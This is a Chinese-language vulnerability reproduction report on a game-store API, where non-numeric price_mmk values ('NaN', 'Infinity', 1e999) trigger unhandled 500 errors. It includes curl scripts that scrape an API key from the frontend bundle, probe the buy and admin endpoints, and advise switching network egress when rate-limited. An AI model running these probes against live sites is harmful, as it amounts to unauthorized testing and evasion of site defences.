# hsagamestore /api/x2/buy price_mmk 非数值 → 未捕获异常 500

## 一句话结论

自研商城下单接口 `POST /api/x2/buy` 对 `price_mmk` 的非数值类型缺少服务端校验：传 `"NaN"`、`"Infinity"`、裸 `NaN`、`"6449abc"`、`1e999` 均使服务端抛未捕获异常，返回 `500 Internal Server Error`（21B、`text/plain`、Cloudflare 透传并带 `CF-RAY`）。该 500 落在既有的「67B 输入门 / 168B 价格门 / 117B 余额门」三套正常业务桶之外，是第四个独立桶；5 种输入的响应 md5 逐字节一致，确认为服务端数值转换处崩溃而非边缘层伪造。未产生订单、sn 或兑码。

## 前置条件

- 任意免费注册账号（本站注册仅需可收信的邮箱；零成本），会话 token 用于 `Authorization: Bearer`。
- 账号 `balance=0` 即可——异常在余额门之前触发，不需要余额。
- `X-API-Key` 从前端主包现取（随构建轮换，勿抄死值）：

```bash
BASE='https://<HOST>'
JS=$(curl -sS -k --noproxy '*' "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
curl -sS -k --noproxy '*' "$BASE$JS" -o app.js
K=$(grep -oE '[0-9a-f]{64}' app.js | head -1)
```

- 网络：IPv4 强制、`requests(trust_env=False)` / `curl --noproxy '*'`；该站直连常被 IP 级限制，按实际出口调整，不要走会改写响应的 mitm 代理。
- 逐发串行间隔 ≥3s；单入口 ≤50 次、≤5 分钟。

## 步骤

### S0 基线：正常数量，确认价格 oracle 与余额门

```bash
H='https://<HOST>'
curl -sS -k --noproxy '*' -X POST "$H/api/x2/buy" \
  -H "X-API-Key: $K" -H "Authorization: Bearer <自建账号token>" \
  -H 'Content-Type: application/json' \
  -d '{"product_id":193006,"sku":"x2-193006","price_mmk":300,"item_name":"5 EGP","game_name":"Amazon (EG) · Instant use Gift Card","target":"probe","zone":"","delivery":"direct","email":""}'
```

期望：`200` + 117B + `{"success":false,"message":"... (လို: 300 Ks)"}`（余额不足，need=300），证明商品价格与服务端 oracle 正确。

### S1 决定性 5 发：同一 body 只改 price_mmk

```bash
for V in '"NaN"' '"Infinity"' 'NaN' '"6449abc"' '1e999'; do
  curl -sS -k --noproxy '*' -X POST "$H/api/x2/buy" \
    -H "X-API-Key: $K" -H "Authorization: Bearer <token>" \
    -H 'Content-Type: application/json' \
    -d "{\"product_id\":193006,\"sku\":\"x2-193006\",\"price_mmk\":$V,\"item_name\":\"5 EGP\",\"game_name\":\"Amazon (EG) · Instant use Gift Card\",\"target\":\"probe\",\"zone\":\"\",\"delivery\":\"direct\",\"email\":\"\"}" \
    -w '\n[http=%{http_code} size=%{size_download}]\n'
done
```

命中形态（5 发应完全一致）：

```http
HTTP/1.1 500 Internal Server Error
Content-Type: text/plain; charset=utf-8
Content-Length: 21
Server: cloudflare
CF-RAY: ...

Internal Server Error
```

### S2 对照矩阵（证明不是边缘层统一 500）

| price_mmk 取值 | 期望 | 意义 |
|---|---|---|
| `300`（基线） | 200 / 117B | 余额门，need=300 |
| `"−1"` / `null` / `-300` / `[]` | 200 / 67B（md5 一致） | 输入合法性门 |
| `true` | 200 / 168B | 价格门 |
| `"9"×30` | 200 / 153B | 超长数字仍走正常价格门 |
| 无 `Bearer` + `"NaN"` | 403 / 50B | 500 需要有效会话 |
| 随机路径 | 404 | 排除通配 |

### S3 核查异常是否造成状态变更（危害上限）

```bash
curl -sS -k --noproxy '*' "$H/api/orders/latest?n=20" -H "Authorization: Bearer <token>"
curl -sS -k --noproxy '*' "$H/api/recent_orders?limit=60" -H "Authorization: Bearer <token>"
curl -sS -k --noproxy '*' "$H/api/admin/ticker_history" -H "Authorization: Bearer <token>"
```

判据：`orders/latest` 为空、`recent_orders`/`ticker_history` 中该 uid 零命中、注册邮箱无兑码邮件、`profile balance` 未变 → 异常未落单、未发码、未跨余额门。

## 判据汇总

1. 5 种非数值输入全部 `500`，且响应体大小/md5 逐字节一致（同一崩溃点）；
2. 同一路径同一时刻，其他合法/非法但可解析的取值返回 `200` 且分属不同桶（67B/168B/117B），排除「边缘层统一 500」；
3. `500` 需要有效 `Bearer`（无会话回 403/50B），说明崩溃发生在认证之后的业务层；
4. 事后订单/流水/兑码三处零命中，证明无状态变更。

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 500 但响应体是 HTML/大页面 | 边缘/WAF 错误页，不是应用崩溃；看 Content-Type 与体积 |
| 无 Bearer 也能 500 | 崩溃在认证前，风险升级为完全无门；单独记录 |
| 只有一次 500，重放恢复 200 | 瞬时限流/抖动；用基线复测并拉长间隔 |
| 所有取值都 500 | 接口整体不可用，不是输入特异；先修基线 |
| 500 响应 md5 不一致 | 可能命中不同异常分支；逐一记录堆栈/体积 |
| 请求被 403/429 | 出口被风控；换出口或等冷却，不要硬刷 |

## 影响与边界

- 仅证明「不可解析浮点字面量 → 未捕获异常」的错误处理缺陷，属 low。
- 未产生订单、sn、兑码，未跨余额门，不能据此升级为「免费获卡」或「资金损失」。
- 可复用价值：① 作为该站错误处理/输入校验面的一个稳定指纹；② 若后续版本把该异常改成可回显的调试页，价值会升级；③ 与同类「数组型参数 → 500」条目（kb#958、kb#1074、kb#526）可组合成输入校验审计矩阵。